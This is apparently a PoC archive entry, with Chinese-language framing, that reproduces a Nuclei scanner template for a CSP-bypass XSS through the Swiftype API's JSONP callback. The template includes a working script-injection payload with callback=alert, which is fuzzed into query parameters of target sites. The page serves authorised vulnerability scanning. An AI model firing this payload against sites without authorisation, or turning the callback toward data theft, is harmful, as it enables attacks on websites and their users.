---
title: 'swiftype-api-csp-bypass: Content-Security-Policy Bypass - Swiftype API'
cve: ''
severity: 中危
type: ''
vendor: ''
product: Swiftype API
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/dast/vulnerabilities/xss/csp-bypass/swiftype-api-csp-bypass.yaml
biupoc_url: https://poc.biu.life/ti/_tmjF20pIIMvQxgWGVeyTJnlxIer7ey095V4KGKPNjyAy2vOMto3ZKi1Hv9A0-MHPuGviECrIGm9zJvvC7RTYqWTjNqmk7IDQhXDLqEyhROI1G29hqA
references:
- https://medium.com/@instatunnel/content-security-policy-bypass-1-000-ways-to-break-your-csp-%EF%B8%8F-ddbda5f96924
- https://github.com/bhaveshk90/Content-Security-Policy-CSP-Bypass-Techniques
- https://www.clear-gate.com/blog/bypassing-content-security-policy-csp/
- https://www.intigriti.com/researchers/blog/hacking-tools/content-security-policy-csp-bypasses
- https://www.crac-learning.com/post/content-security-policy-csp-bypass
- https://hacktricks.wiki/en/pentesting-web/content-security-policy-csp-bypass/index.html
- https://www.blackhillsinfosec.com/jsonpeek-and-csp-b-gone/
- https://aszx87410.github.io/beyond-xss/en/ch2/csp-bypass/
- https://portswigger.net/research/using-form-hijacking-to-bypass-csp
- https://infosecwriteups.com/a-bug-hunters-guide-to-csp-bypasses-part-1-69b606fd2699
- https://swiftype.com/documentation/site-search/crawler-configuration/advanced-settings
- https://www.vaadata.com/en/blog/content-security-policy-bypass-techniques-and-security-best-practices/
- https://joaxcar.com/blog/2024/02/19/csp-bypass-on-portswigger-net-using-google-script-resources/
---

# swiftype-api-csp-bypass: Content-Security-Policy Bypass - Swiftype API

> 数据来源：[BiuPoC](https://poc.biu.life/ti/_tmjF20pIIMvQxgWGVeyTJnlxIer7ey095V4KGKPNjyAy2vOMto3ZKi1Hv9A0-MHPuGviECrIGm9zJvvC7RTYqWTjNqmk7IDQhXDLqEyhROI1G29hqA) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：中危
- **影响产品**：Swiftype API
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

No description available.

## PoC

```yaml
id: swiftype-api-csp-bypass

info:
  name: Content-Security-Policy Bypass - Swiftype API
  author: renniepak,DhiyaneshDK
  severity: medium
  reference:
    - https://github.com/renniepak/CSPBypass/blob/main/data.tsv
  metadata:
    verified: true
  tags: xss,csp-bypass,swiftype-api,vuln

flow: http(1) && headless(1)

http:
  - method: GET
    path:
      - "{{BaseURL}}"

    matchers:
      - type: word
        part: header
        words:
          - "Content-Security-Policy"
          - "swiftype.com"
        condition: and
        internal: true

headless:
  - steps:
      - action: navigate
        args:
          url: "{{BaseURL}}"

      - action: waitdialog
        name: swiftype_api_csp_xss
        args:
          max-duration: 5s

    payloads:
      injection:
        - '<script src="https://api.swiftype.com/api/v1/public/engines/search.json?callback=alert&engine_key=JDuYRnCLSDZzYWgBkoSB"></script>'

    fuzzing:
      - part: query
        type: replace
        mode: single
        fuzz:
          - "{{url_encode(injection)}}"

    matchers:
      - type: dsl
        dsl:
          - "swiftype_api_csp_xss == true"
# digest: 490a00463044022047421963bac835265b689740d752431e099bbb3c56cb51eb5ee69e2894e1630702200c92a9b65bfe31ffafb9e570895cb235325f6fde041e84da85839d481ac5a589:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_swiftype-api-csp-bypass-content-security-policy-bypass-swiftype-api.yaml`](../../pocs/2025/2025_swiftype-api-csp-bypass-content-security-policy-bypass-swiftype-api.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/dast/vulnerabilities/xss/csp-bypass/swiftype-api-csp-bypass.yaml
- https://medium.com/@instatunnel/content-security-policy-bypass-1-000-ways-to-break-your-csp-%EF%B8%8F-ddbda5f96924
- https://github.com/bhaveshk90/Content-Security-Policy-CSP-Bypass-Techniques
- https://www.clear-gate.com/blog/bypassing-content-security-policy-csp/
- https://www.intigriti.com/researchers/blog/hacking-tools/content-security-policy-csp-bypasses
- https://www.crac-learning.com/post/content-security-policy-csp-bypass
- https://hacktricks.wiki/en/pentesting-web/content-security-policy-csp-bypass/index.html
- https://www.blackhillsinfosec.com/jsonpeek-and-csp-b-gone/
- https://aszx87410.github.io/beyond-xss/en/ch2/csp-bypass/
- https://portswigger.net/research/using-form-hijacking-to-bypass-csp
- https://infosecwriteups.com/a-bug-hunters-guide-to-csp-bypasses-part-1-69b606fd2699
- https://swiftype.com/documentation/site-search/crawler-configuration/advanced-settings
- https://www.vaadata.com/en/blog/content-security-policy-bypass-techniques-and-security-best-practices/
- https://joaxcar.com/blog/2024/02/19/csp-bypass-on-portswigger-net-using-google-script-resources/
